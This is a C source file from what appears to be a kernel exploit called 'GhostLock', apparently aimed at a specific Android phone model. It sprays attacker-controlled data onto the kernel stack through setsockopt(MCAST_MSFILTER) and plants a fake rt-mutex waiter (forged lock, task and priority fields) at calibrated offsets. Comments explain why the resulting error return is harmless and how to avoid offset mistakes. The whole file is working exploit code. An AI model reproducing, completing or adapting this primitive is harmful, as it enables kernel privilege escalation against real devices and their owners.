/* GhostLock stamp primitive -- see include/stamp.h for the model and the
 * measured carrier geometry this relies on. */
#define _GNU_SOURCE
#include "stamp.h"

#include <errno.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#include "target_hma_al00.h"

#ifndef MCAST_MSFILTER
#define MCAST_MSFILTER 48
#endif

#define SOL_IP 0

int stamp_open(void)
{
    return socket(AF_INET, SOCK_DGRAM, 0);
}

void stamp_close(int fd)
{
    if (fd >= 0)
        close(fd);
}

/*
 * struct group_filter (what MCAST_MSFILTER expects):
 *     uint32_t gf_interface;      // +0
 *     struct sockaddr_storage gf_group;   // +4, 128 bytes
 *     uint32_t gf_fmode;          // +132
 *     uint32_t gf_numsrc;         // +136
 *     struct sockaddr_storage gf_slist[1]; // +140
 *
 * The kernel validates sin_family and looks the group up, which fails with
 * EADDRNOTAVAIL on a machine with no multicast route -- but only *after* the
 * 0x108-byte copy_from_user() we are here for.  That is why EADDRNOTAVAIL is
 * the expected, benign return value.
 */
void stamp_build(uint8_t payload[CAR_MCAST_LEN_SAFE], const struct fake_waiter *w,
                 unsigned prio_off)
{
    memset(payload, 0, CAR_MCAST_LEN_SAFE);

    /* Header that keeps the syscall on the MCAST_MSFILTER path and gets past
     * the "optlen >= GROUP_FILTER_SIZE(0)" check. */
    *(uint32_t *)(payload + 0) = 0;                 /* gf_interface */
    *(uint16_t *)(payload + 4) = AF_INET;           /* gf_group.ss_family */
    *(uint32_t *)(payload + 132) = 0;               /* gf_fmode */
    *(uint32_t *)(payload + 136) = 0;               /* gf_numsrc */

    /* Derive the other fields from the one number the calibration produces.
     *
     * SIGN MATTERS: a higher payload index is a SHALLOWER stack depth, and a
     * shallower depth is a LOWER offset inside the waiter struct (because the
     * struct grows away from the stack top).  So a field whose struct offset
     * is below prio's sits at a HIGHER payload index:
     *
     *     lock_index = prio_index + (WAITER_PRIO_OFF - WAITER_LOCK_OFF)
     *
     * Getting this backwards silently writes a plausible-looking value to the
     * wrong place, which is exactly the kind of bug that "works" until it is
     * used for real. */
    if (w->lock) {
        long o = (long)prio_off + (WAITER_PRIO_OFF - WAITER_LOCK_OFF);
        if (o >= 0 && o + 8 <= CAR_MCAST_LEN_SAFE)
            *(uint64_t *)(payload + o) = w->lock;
    }
    if (w->task) {
        long o = (long)prio_off + (WAITER_PRIO_OFF - WAITER_TASK_OFF);
        if (o >= 0 && o + 8 <= CAR_MCAST_LEN_SAFE)
            *(uint64_t *)(payload + o) = w->task;
    }
    if (w->prio) {
        long o = (long)prio_off;
        if (o >= 0 && o + 4 <= CAR_MCAST_LEN_SAFE)
            *(uint32_t *)(payload + o) = w->prio;
    }
    if (w->deadline) {
        long o = (long)prio_off - (WAITER_DEADLINE_OFF - WAITER_PRIO_OFF);
        if (o >= 0 && o + 4 <= CAR_MCAST_LEN_SAFE)
            *(uint32_t *)(payload + o) = w->deadline;
    }
}

int stamp_fire(int fd, const uint8_t payload[CAR_MCAST_LEN_SAFE])
{
    errno = 0;
    int r = setsockopt(fd, SOL_IP, MCAST_MSFILTER, payload, CAR_MCAST_LEN);
    if (r == 0)
        return 0;
    /* The copy_from_user happened before validation, so EFBIG/EINVAL/EFAULT
     * would mean we never got that far; EADDRNOTAVAIL and friends are fine. */
    if (errno == EFAULT || errno == EINVAL)
        return -1;
    return 0;
}
